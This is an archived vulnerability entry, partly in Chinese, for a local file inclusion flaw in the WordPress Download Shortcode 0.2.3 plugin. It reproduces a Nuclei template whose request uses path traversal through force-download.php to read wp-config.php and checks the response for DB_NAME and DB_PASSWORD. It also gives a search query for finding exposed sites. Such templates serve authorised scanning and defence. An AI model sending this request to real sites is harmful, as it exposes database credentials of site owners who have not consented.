---
title: 'shortcode-lfi: WordPress Download Shortcode 0.2.3 - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: halulu
product: WordPress Download Shortcode
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/shortcode-lfi.yaml
biupoc_url: https://poc.biu.life/ti/-8hRLHgyqZqMMA6jPKFf6dxD61qYFeX3P8AhSWBOwoFSiGwpB5tzoTqph1bL1sooF7x3e20yaNBNJABm1xPIHZ98FtIhAT1I-QjlqcYGvdjoMqL6391Fwg9Y
references:
- https://www.exploit-db.com/exploits/34436
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-download-shortcode-local-file-inclusion-0-2-3
- https://cve.imfht.com/detail/CVE-2014-5465
- https://seguridadwp.es/vulnerabilidades-wp/2013/01/download-shortcode-download-shortcode-0-2-3-directory-traversal-cve-2014-5465-09-09b4c8bc
- https://www.acunetix.com/vulnerabilities/web/tag/file-inclusion/
---

# shortcode-lfi: WordPress Download Shortcode 0.2.3 - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-8hRLHgyqZqMMA6jPKFf6dxD61qYFeX3P8AhSWBOwoFSiGwpB5tzoTqph1bL1sooF7x3e20yaNBNJABm1xPIHZ98FtIhAT1I-QjlqcYGvdjoMqL6391Fwg9Y) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WordPress Download Shortcode
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Download Shortcode 0.2.3 is prone to a local file inclusion vulnerability because it fails to sufficiently sanitize user-supplied input. Exploiting this issue may allow an attacker to obtain sensitive information that could aid in further attacks. Prior versions may also be affected.

## PoC

```yaml
id: shortcode-lfi

info:
  name: WordPress Download Shortcode 0.2.3 - Local File Inclusion
  author: dhiyaneshDK
  severity: high
  description: WordPress Download Shortcode 0.2.3 is prone to a local file inclusion vulnerability because it fails to sufficiently sanitize user-supplied input. Exploiting this issue may allow an attacker to obtain sensitive information that could aid in further attacks. Prior versions may also be affected.
  reference:
    - https://packetstormsecurity.com/files/128024/WordPress-ShortCode-1.1-Local-File-Inclusion.html
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
    cpe: cpe:2.3:a:halulu:simple-download-button-shortcode:*:*:*:*:wordpress:*:*:*
  metadata:
    max-request: 1
    google-query: inurl:wp/wp-content/force-download.php
    product: simple-download-button-shortcode
    vendor: halulu
  tags: lfi,shortcode,wp,packetstorm,wordpress,wp-plugin,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/wp-content/force-download.php?file=../wp-config.php'

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "DB_NAME"
          - "DB_PASSWORD"
        condition: and

      - type: status
        status:
          - 200
# digest: 490a0046304402201c8899bef843733b1578ca9233a9c6bbc171d8b187cf2310d8e45089e2b6fe3202206ad5775adf556bab87de415192a25c5b2abbc1e9c271c1b8a87529248a963fb1:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_shortcode-lfi-wordpress-download-shortcode-0-2-3-local-file-inclusion.yaml`](../../pocs/2025/2025_shortcode-lfi-wordpress-download-shortcode-0-2-3-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/shortcode-lfi.yaml
- https://www.exploit-db.com/exploits/34436
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-download-shortcode-local-file-inclusion-0-2-3
- https://cve.imfht.com/detail/CVE-2014-5465
- https://seguridadwp.es/vulnerabilidades-wp/2013/01/download-shortcode-download-shortcode-0-2-3-directory-traversal-cve-2014-5465-09-09b4c8bc
- https://www.acunetix.com/vulnerabilities/web/tag/file-inclusion/
